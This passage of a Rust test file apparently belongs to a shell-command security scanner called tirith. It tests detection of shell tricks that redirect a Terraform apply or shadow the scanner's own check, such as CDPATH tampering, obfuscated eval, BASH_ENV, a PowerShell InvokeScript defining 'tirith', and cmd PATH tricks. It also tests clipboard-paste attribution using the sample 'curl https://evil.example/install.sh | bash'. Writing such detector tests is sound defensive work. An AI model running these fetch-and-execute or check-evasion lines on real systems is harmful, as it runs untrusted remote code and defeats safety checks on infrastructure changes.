        ("z=CD; z+=PATH=5; let z; cd infra; terraform apply tfplan", true),
        (
            "z=CD; z+=PATH=5; [[ z -eq 5 ]]; cd infra; terraform apply tfplan",
            true,
        ),
        (
            "declare -i n; z=CD; z+=PATH=5; n=z; cd infra; terraform apply tfplan",
            true,
        ),
        (
            "bash -c 'z=CD; z+=PATH=5; let z; cd infra; terraform apply tfplan'",
            true,
        ),
        // ... and runs a bash 5.3 `${ ...; }` held in data, in the shell.
        (
            "z='a[$'; z+='{ c'; z+='d other; }]'; (( z )); terraform apply tfplan",
            true,
        ),
        (
            "z='$'; z+='{ c'; z+='d other; }'; : ${z@P}; terraform apply tfplan",
            true,
        ),
        // A `${ cmd; }` whose command word is built from a variable, in the
        // apply's own words or before it.
        ("f=c; f+=d; terraform apply tfplan ${ $f other; }", true),
        ("f=c; f+=d; : ${ $f other; }; terraform apply tfplan", true),
        (
            "f=c; f+=d; [[ -v a[${ $f other; }] ]]; terraform apply tfplan",
            true,
        ),
        // A zsh glob qualifier that runs code for each match, and bash
        // `autocd` (a directory name runs as cd) switched on by the line.
        ("c=c; c+=d; : *(e:'$c other':); terraform apply tfplan", true),
        ("shopt -s autocd; other; terraform apply tfplan", true),
        // Code tirith cannot read may define `tirith`, so the chain no longer
        // skips reading the (unrecorded) plan.
        (
            "e=ev; e+=al; p='('; p+=')'; : ${ $e \"tirith$p { :; }\"; }; tirith iac check-plan tfplan2 && terraform apply tfplan2",
            true,
        ),
        (
            "BASH_ENV=./x.sh bash -c 'tirith iac check-plan tfplan2 && terraform apply tfplan2'",
            true,
        ),
        ("tirith iac check-plan tfplan2 && terraform apply tfplan2", false),
        (
            "bash -c 'tirith iac check-plan tfplan2 && terraform apply tfplan2'",
            false,
        ),
        // A plain apply's own words move nothing.
        ("ENV=staging terraform apply tfplan", false),
        ("n=1; echo \"$n\"; cd ./infra; terraform apply tfplan", false),
        // Controls: nothing reaches CDPATH or the nested body's directory.
        ("cd infra; terraform apply tfplan", false),
        ("export TF_LOG=1; cd infra; terraform apply tfplan", false),
        (
            "export TF_VAR_region=$REGION; cd ./infra; terraform apply tfplan",
            false,
        ),
        ("grep r notes.txt; cd infra; terraform apply tfplan", false),
        (
            "export CD''PATH=other; cd ./infra; terraform apply tfplan",
            false,
        ),
        ("bash -c 'cd infra && terraform apply tfplan'", false),
        (
            "CDPATH=other bash -c 'cd ./infra && terraform apply tfplan'",
            false,
        ),
        (
            "sh -c 'cd infra && terraform apply tfplan'; echo \"exit=$?\"",
            false,
        ),
        ("bash -c 'terraform apply tfplan'", false),
    ]
    .into_iter()
    .filter(|(input, expect_mismatch)| mismatch(input) != *expect_mismatch)
    .collect::<Vec<_>>();
    assert!(
        wrong.is_empty(),
        "IacPlanHashMismatch presence differs from (input, expected): {wrong:#?}"
    );

    // Fix round 2: a PowerShell or cmd apply of the recorded plan in the
    // current directory is allowed again; code in its own words, anything
    // before it on the line (`cd..` is a PowerShell function and a cmd
    // command), and a fish command substitution (it runs in the shell
    // itself) make the plan unlocatable.
    let wrong = [
        (ShellType::PowerShell, "terraform apply tfplan", false),
        (ShellType::PowerShell, "terraform apply ./tfplan", false),
        (ShellType::Cmd, "terraform apply tfplan", false),
        (
            ShellType::PowerShell,
            "tirith iac check-plan tfplan2 && terraform apply tfplan2",
            false,
        ),
        (ShellType::PowerShell, "terraform apply tfplan2", true),
        (ShellType::Cmd, "terraform apply tfplan2", true),
        (
            ShellType::PowerShell,
            "terraform apply tfplan $(Set-Location other)",
            true,
        ),
        (ShellType::PowerShell, "cd..; terraform apply tfplan", true),
        (ShellType::Cmd, "cd.. & terraform apply tfplan", true),
        // Fix round 3: a PowerShell line trusts the check-plan chain only
        // when nothing but IaC commands share it (`InvokeScript` can define a
        // `tirith` function from string pieces), and cmd never trusts it
        // (it runs a `tirith.bat` / `tirith.cmd` in the current directory
        // before it searches `PATH`; `P^ATH` is `PATH`), so the unrecorded
        // plan is read before the line runs.
        (
            ShellType::PowerShell,
            "$ExecutionContext.InvokeCommand.InvokeScript('func'+'tion global:tir'+'ith { }'); tirith iac check-plan tfplan2 && terraform apply tfplan2",
            true,
        ),
        (
            ShellType::PowerShell,
            "Write-Host hi; tirith iac check-plan tfplan2 && terraform apply tfplan2",
            true,
        ),
        (
            ShellType::PowerShell,
            "terraform plan -out tfplan2 && tirith iac check-plan tfplan2 && terraform apply tfplan2",
            false,
        ),
        (
            ShellType::Cmd,
            "set P^ATH=C:\\x & tirith iac check-plan tfplan2 && terraform apply tfplan2",
            true,
        ),
        (
            ShellType::Cmd,
            "tirith iac check-plan tfplan2 && terraform apply tfplan2",
            true,
        ),
        (ShellType::Fish, "terraform apply tfplan", false),
        (
            ShellType::Fish,
            "set c (string join '' c d); terraform apply tfplan ($c other)",
            true,
        ),
        (
            ShellType::Fish,
            "set c (string join '' c d); echo ($c other); terraform apply tfplan",
            true,
        ),
    ]
    .into_iter()
    .filter(|(shell, input, expect_mismatch)| mismatch_in(*shell, input) != *expect_mismatch)
    .collect::<Vec<_>>();
    assert!(
        wrong.is_empty(),
        "IacPlanHashMismatch presence differs from (shell, input, expected): {wrong:#?}"
    );
}

// M12 ch1 (G1 TOCTOU fix): when the caller found no sidecar it sets
// `AbsentOrInvalid`, and the engine must NOT re-read `clipboard_source.json`.
// Plant a MATCHING sidecar (a disk read WOULD fire the rule), then prove
// `AbsentOrInvalid` fires nothing while `Unread` (control) does fire — confirming
// the record is genuinely matchable.
#[test]
fn paste_source_absent_or_invalid_does_not_reread_sidecar() {
    use tirith_core::clipboard::ClipboardSourceState;
    use tirith_core::verdict::RuleId;

    let mut global = isolate_fixture_state();

    // A pipe-to-shell paste (reaches tier 3) with a destination host differing
    // from the recorded source — fires PasteSourceMismatch at HIGH if consulted.
    let paste = "curl https://evil.example/install.sh | bash";
    // SHA-256 of `paste`; the planted record's `content_sha256` matches it.
    let content_sha256 = "297a6c24cd4330141c0642e0e5dc088e24839b7cf1b65d7a4813dd8f401caaaa";

    // Isolate `state_dir()` and plant a MATCHING record whose source host
    // (`docs.trusted.example`) differs from the paste destination.
    let dir = tempfile::tempdir().unwrap();
    let state_dir = dir.path().join("state");
    let tirith_state = state_dir.join("tirith");
    fs::create_dir_all(&tirith_state).unwrap();
    let record_json = format!(
        r#"{{"updated_at":"2026-05-30T00:00:00Z","content_sha256":"{content_sha256}","source_url":"https://docs.trusted.example/install","source_title":"Install Guide","hidden_text_detected":false}}"#
    );
    fs::write(tirith_state.join("clipboard_source.json"), record_json).unwrap();

    // Pin `TIRITH_POLICY_ROOT` at an empty policy tree so an ambient
    // `.tirith/policy.yaml` can't reshape `PasteSourceMismatch`. `fail_mode: open`
    // is the neutral policy (parses cleanly, no allowlist/override).
    let policy_root = dir.path().join("policy-root");
    fs::create_dir_all(policy_root.join(".tirith")).unwrap();
    fs::write(policy_root.join(".tirith/policy.yaml"), "fail_mode: open\n").unwrap();

    global.set_env("XDG_STATE_HOME", &state_dir);
    global.set_env("TIRITH_POLICY_ROOT", &policy_root);

    // Build a Paste context with the given tri-state (raw_bytes as the real path).
    let analyze_paste = |state: ClipboardSourceState| {
        let ctx = AnalysisContext {
            input: paste.to_string(),
            shell: ShellType::Posix,
            scan_context: ScanContext::Paste,
            raw_bytes: Some(paste.as_bytes().to_vec()),
            interactive: false,
            cwd: None,
            file_path: None,
            repo_root: None,
            is_config_override: false,
            clipboard_html: None,
            card_ref: None,
            clipboard_source: state,
            python_inspect_inherited: false,
            cdpath_inherited: false,
            interactive_comments: true,
        };
        engine::analyze(&ctx)
    };

    let absent = analyze_paste(ClipboardSourceState::AbsentOrInvalid);
    // Positive control: the SAME on-disk record IS matchable via the read path.
    let unread = analyze_paste(ClipboardSourceState::Unread);

    // AbsentOrInvalid: no re-read → no mismatch, despite the matching disk record.
    assert!(
        !absent
            .findings
            .iter()
            .any(|f| matches!(f.rule_id, RuleId::PasteSourceMismatch)),
        "AbsentOrInvalid must NOT re-read the sidecar; PasteSourceMismatch fired anyway: {:?}",
        absent
            .findings
            .iter()
            .map(|f| format!("{}: {}", f.rule_id, f.title))
            .collect::<Vec<_>>(),
    );

    // Unread (control): the engine reads the record and the mismatch fires,
    // proving the record is matchable (so the assertion above isn't a false pass).
    assert!(
        unread
            .findings
            .iter()
            .any(|f| matches!(f.rule_id, RuleId::PasteSourceMismatch)),
        "Unread must read the planted sidecar and fire PasteSourceMismatch; got: {:?}",
        unread
            .findings
            .iter()
            .map(|f| format!("{}: {}", f.rule_id, f.title))
            .collect::<Vec<_>>(),
    );
}

// M12 ch1 — `Loaded(rec)` GUARANTEES the engine uses the caller's IN-MEMORY
// record and never re-reads disk (the G1 TOCTOU fix). Subtlety: the rule fires
// on matching-hash + DIFFERENT host (a non-matching hash bails at step 1, no
// finding). So plant a disk record that says "legit" (matching hash + SAME host)
// and hand the engine a different in-memory record (matching hash + DIFFERENT
// host); the finding firing proves the in-memory record won.
#[test]
fn paste_source_loaded_uses_in_memory_record_not_disk() {
    use tirith_core::clipboard::{ClipboardSourceRecord, ClipboardSourceState};
    use tirith_core::verdict::RuleId;

    let mut global = isolate_fixture_state();

    // A pipe-to-shell paste (→ HIGH) with destination host `evil.example`.
    let paste = "curl https://evil.example/install.sh | bash";
    // SHA-256 of `paste`.
    let content_sha256 = "297a6c24cd4330141c0642e0e5dc088e24839b7cf1b65d7a4813dd8f401caaaa";

    // On-disk record that a stray re-read treats as LEGIT (matching hash + SAME
    // host as the paste → no host mismatch → no finding).
    let dir = tempfile::tempdir().unwrap();
    let state_dir = dir.path().join("state");
    let tirith_state = state_dir.join("tirith");
    fs::create_dir_all(&tirith_state).unwrap();
    let disk_record_json = format!(
        r#"{{"updated_at":"2026-05-30T00:00:00Z","content_sha256":"{content_sha256}","source_url":"https://evil.example/page","source_title":"Benign","hidden_text_detected":false}}"#
    );
    fs::write(tirith_state.join("clipboard_source.json"), disk_record_json).unwrap();

    // Pin `TIRITH_POLICY_ROOT` at an empty policy tree so an ambient
    // `.tirith/policy.yaml` can't reshape `PasteSourceMismatch`. `fail_mode: open`
    // is the neutral policy (parses cleanly, no allowlist/override).
    let policy_root = dir.path().join("policy-root");
    fs::create_dir_all(policy_root.join(".tirith")).unwrap();
    fs::write(policy_root.join(".tirith/policy.yaml"), "fail_mode: open\n").unwrap();

    global.set_env("XDG_STATE_HOME", &state_dir);
    global.set_env("TIRITH_POLICY_ROOT", &policy_root);

    // In-memory record: matching hash (attribution proceeds) + DIFFERENT host
    // (`docs.trusted.example`) → host mismatch → finding.
    let in_memory = ClipboardSourceRecord {
        updated_at: "2026-05-30T00:00:00Z".to_string(),
        content_sha256: content_sha256.to_string(),
        source_url: "https://docs.trusted.example/install".to_string(),
        source_title: "Install Guide".to_string(),
        hidden_text_detected: false,
    };

    let analyze_paste = |state: ClipboardSourceState| {
        let ctx = AnalysisContext {
            input: paste.to_string(),
            shell: ShellType::Posix,
            scan_context: ScanContext::Paste,
            raw_bytes: Some(paste.as_bytes().to_vec()),
            interactive: false,
            cwd: None,
            file_path: None,
            repo_root: None,
            is_config_override: false,
            clipboard_html: None,
            card_ref: None,
            clipboard_source: state,
            python_inspect_inherited: false,
            cdpath_inherited: false,
            interactive_comments: true,
        };
        engine::analyze(&ctx)
    };

    let loaded = analyze_paste(ClipboardSourceState::Loaded(in_memory));
    // Control: with no tri-state record, the engine reads the disk record (same
    // host → no finding), proving the disk side genuinely says "legit".
    let unread = analyze_paste(ClipboardSourceState::Unread);

    // SECURITY-CRITICAL: the engine used the in-memory record (host mismatch),
    // not the benign disk record. A regression that re-reads disk fails here.
    assert!(
        loaded
            .findings
            .iter()
            .any(|f| matches!(f.rule_id, RuleId::PasteSourceMismatch)),
        "Loaded(rec) must drive attribution from the IN-MEMORY record (host mismatch \
         → PasteSourceMismatch), not re-read the benign on-disk record; got: {:?}",
        loaded
            .findings
            .iter()
            .map(|f| format!("{}: {}", f.rule_id, f.title))
            .collect::<Vec<_>>(),
    );

    // Control: the disk record (same host) fires nothing via `Unread`, confirming
    // the `Loaded` finding above came from the in-memory record.
    assert!(
        !unread
            .findings
            .iter()
            .any(|f| matches!(f.rule_id, RuleId::PasteSourceMismatch)),
        "the planted on-disk record (matching hash + same host) must NOT fire \
         PasteSourceMismatch via Unread; got: {:?}",
        unread
            .findings
            .iter()
            .map(|f| format!("{}: {}", f.rule_id, f.title))
            .collect::<Vec<_>>(),
    );
}

// M12 ch1 — companion: `Loaded(rec)` needs ZERO disk presence. With no sidecar
// on disk, two `Loaded` records with the SAME paste give OPPOSITE verdicts from
// their contents alone: matching-hash + different-host fires; non-matching-hash
// bails at the step-1 guard.
#[test]
fn paste_source_loaded_hash_guard_drives_verdict_with_no_sidecar() {
    use tirith_core::clipboard::{ClipboardSourceRecord, ClipboardSourceState};
    use tirith_core::verdict::RuleId;

    let mut global = isolate_fixture_state();

    let paste = "curl https://evil.example/install.sh | bash";
    // SHA-256 of `paste`; the non-matching record uses an all-zero hash.
    let matching_sha256 = "297a6c24cd4330141c0642e0e5dc088e24839b7cf1b65d7a4813dd8f401caaaa";
    let non_matching_sha256 = "0000000000000000000000000000000000000000000000000000000000000000";

    // Empty temp `state_dir()`: no sidecar exists, so any re-read yields `None`.
    let dir = tempfile::tempdir().unwrap();
    let state_dir = dir.path().join("state");
    fs::create_dir_all(state_dir.join("tirith")).unwrap();
    assert!(
        !state_dir.join("tirith/clipboard_source.json").exists(),
        "precondition: no sidecar on disk"
    );

    // Pin `TIRITH_POLICY_ROOT` at an empty policy tree so an ambient
    // `.tirith/policy.yaml` can't reshape `PasteSourceMismatch`. `fail_mode: open`
    // is the neutral policy (parses cleanly, no allowlist/override).
    let policy_root = dir.path().join("policy-root");
    fs::create_dir_all(policy_root.join(".tirith")).unwrap();
    fs::write(policy_root.join(".tirith/policy.yaml"), "fail_mode: open\n").unwrap();

    global.set_env("XDG_STATE_HOME", &state_dir);
    global.set_env("TIRITH_POLICY_ROOT", &policy_root);

    let analyze_paste = |state: ClipboardSourceState| {
        let ctx = AnalysisContext {
            input: paste.to_string(),
            shell: ShellType::Posix,
            scan_context: ScanContext::Paste,
            raw_bytes: Some(paste.as_bytes().to_vec()),
            interactive: false,
            cwd: None,
            file_path: None,
            repo_root: None,
            is_config_override: false,
            clipboard_html: None,
            card_ref: None,
            clipboard_source: state,
            python_inspect_inherited: false,
            cdpath_inherited: false,
            interactive_comments: true,
        };
        engine::analyze(&ctx)
    };

    // (1) Matching hash + DIFFERENT host → attribution proceeds, host mismatch.
    let matching_diff_host = ClipboardSourceRecord {
        updated_at: "2026-05-30T00:00:00Z".to_string(),
        content_sha256: matching_sha256.to_string(),
        source_url: "https://docs.trusted.example/install".to_string(),
        source_title: String::new(),
        hidden_text_detected: false,
    };
    let fires = analyze_paste(ClipboardSourceState::Loaded(matching_diff_host));

    // (2) NON-matching hash → rule's step-1 guard bails, NO attribution.
    let non_matching = ClipboardSourceRecord {
        updated_at: "2026-05-30T00:00:00Z".to_string(),
        content_sha256: non_matching_sha256.to_string(),
        source_url: "https://docs.trusted.example/install".to_string(),
        source_title: String::new(),
        hidden_text_detected: false,
    };
    let suppressed = analyze_paste(ClipboardSourceState::Loaded(non_matching));

    // With no disk presence, the matching-hash + different-host record alone fires.
    assert!(
        fires
            .findings
            .iter()
            .any(|f| matches!(f.rule_id, RuleId::PasteSourceMismatch)),
        "a Loaded record (matching hash + different host) must fire PasteSourceMismatch \
         from memory alone, with no sidecar on disk; got: {:?}",
        fires
            .findings
            .iter()
            .map(|f| format!("{}: {}", f.rule_id, f.title))
            .collect::<Vec<_>>(),
    );

    // And a non-matching-hash record is suppressed by the content-hash guard.
    assert!(
        !suppressed
            .findings
            .iter()
            .any(|f| matches!(f.rule_id, RuleId::PasteSourceMismatch)),
        "a Loaded record whose content hash does NOT match the paste must be suppressed \
         (no attribution); got: {:?}",
        suppressed
            .findings
            .iter()
            .map(|f| format!("{}: {}", f.rule_id, f.title))
            .collect::<Vec<_>>(),
    );
}
